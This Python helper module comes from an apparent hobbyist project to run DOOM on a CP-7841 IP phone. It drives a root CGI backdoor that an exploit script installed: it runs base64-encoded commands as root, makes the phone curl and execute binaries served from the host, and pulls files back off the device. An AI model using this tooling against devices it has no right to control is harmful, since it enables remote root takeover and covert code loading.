"""
phone.py — shared helpers for the CP-7841 DOOM pipeline scripts.

Everything goes through the root CGI backdoor installed by 00exploit.py:
    GET http://$PHONE_IP:$PHONE_CGI_PORT/cgi-bin/x.cgi?<base64 shell command>
which runs the command as root on the phone and returns stdout.

Files are pushed by serving them from the host (HTTP) and having the phone
curl them down to X.new + mv (never overwrite a running binary in place).
"""

import base64
import functools
import hashlib
import http.server
import os
import socket
import subprocess
import threading
import time
import urllib.request

# No lab addresses baked in — set via env vars (or --target/--lhost flags on
# the step scripts). PHONE_IP and PHONE_LHOST are required where used.
TARGET = os.environ.get("PHONE_IP")            # the phone
LHOST = os.environ.get("PHONE_LHOST")          # your host, reachable from the phone
CGI_PORT = int(os.environ.get("PHONE_CGI_PORT", "8080"))    # root CGI backdoor port
HTTP_PORT = int(os.environ.get("PHONE_HTTP_PORT", "8878"))  # host staging server


def pcmd(cmd, timeout=25, target=None):
    """Run a shell command as root on the phone; return stdout (str)."""
    tgt = target or TARGET
    if not tgt:
        raise SystemExit("[!] no phone IP: export PHONE_IP or pass --target")
    url = "http://%s:%d/cgi-bin/x.cgi?%s" % (
        tgt, CGI_PORT, base64.b64encode(cmd.encode()).decode(),
    )
    try:
        with urllib.request.urlopen(url, timeout=timeout) as r:
            return r.read().decode("utf-8", "replace")
    except Exception as e:  # backdoor dead/absent
        return "\x00ERROR:%s" % e


def alive():
    out = pcmd("echo PONG", timeout=10)
    return out.strip() == "PONG"


def md5sum(path):
    h = hashlib.md5()
    with open(path, "rb") as f:
        for chunk in iter(lambda: f.read(65536), b""):
            h.update(chunk)
    return h.hexdigest()



_SERVED = set()  # (bind, port, directory) servers started by this process


def start_http_server(directory, port=None, bind=None):
    """Serve `directory` on host:port in a daemon thread; return base URL."""
    bind = bind or LHOST
    port = port or HTTP_PORT
    if not bind:
        raise SystemExit("[!] no host IP: export PHONE_LHOST (address the phone can reach)")
    directory = os.path.abspath(directory)
    key = (bind, port, directory)
    if key not in _SERVED:
        handler = functools.partial(http.server.SimpleHTTPRequestHandler, directory=directory)
        try:
            httpd = http.server.ThreadingHTTPServer((bind, port), handler)
        except OSError as e:
            raise SystemExit("[!] cannot bind %s:%d (%s) — port held by another process? "
                             "free it or set PHONE_HTTP_PORT" % (bind, port, e))
        threading.Thread(target=httpd.serve_forever, daemon=True).start()
        _SERVED.add(key)
    return "http://%s:%d" % (bind, port)


def push(local_path, remote_path, serve_dir, target=None, quiet=False):
    """Push a local file to the phone via HTTP + curl, md5-verified.

    Downloads to <remote>.new then mv -f into place: overwriting a *running*
    binary in place fails silently (ETXTBSY) on this device.
    """
    tgt = target or TARGET
    name = os.path.basename(remote_path)
    if serve_dir is None:
        serve_dir = os.path.dirname(local_path)
    base = start_http_server(os.path.abspath(serve_dir))
    want = md5sum(local_path)
    out = pcmd(
        "curl -s -m 60 -o {r}.new {b}/{n} && mv -f {r}.new {r} && chmod +x {r} && md5sum {r}".format(
            r=remote_path, b=base, n=name
        ),
        timeout=90,
        target=tgt,
    )
    got = out.split()[0] if out and out.split() else ""
    ok = got == want
    if not quiet:
        print("  %-14s %s (%s)" % (name, "OK" if ok else "FAILED", got[:8] or "no md5"))
    return ok


def pull_b64(remote_path, target=None):
    """Pull a file off the phone as base64 through the CGI (single ~100 KB blob)."""
    out = pcmd("base64 %s" % remote_path, target=target, timeout=60)
    lines = [ln.strip() for ln in out.splitlines() if ln.strip()]
    blob = "".join(ln for ln in lines if all(c in "ABCDEFGHIJKLMNOPQRSTUVWXYZabcdefghijklmnopqrstuvwxyz0123456789+/=" for c in ln))
    try:
        return base64.b64decode(blob)
    except Exception:
        return b""


def ensure(cond, msg):
    if not cond:
        print("[!] " + msg)
        raise SystemExit(1)


def banner(s):
    print("\n=== %s ===" % s)
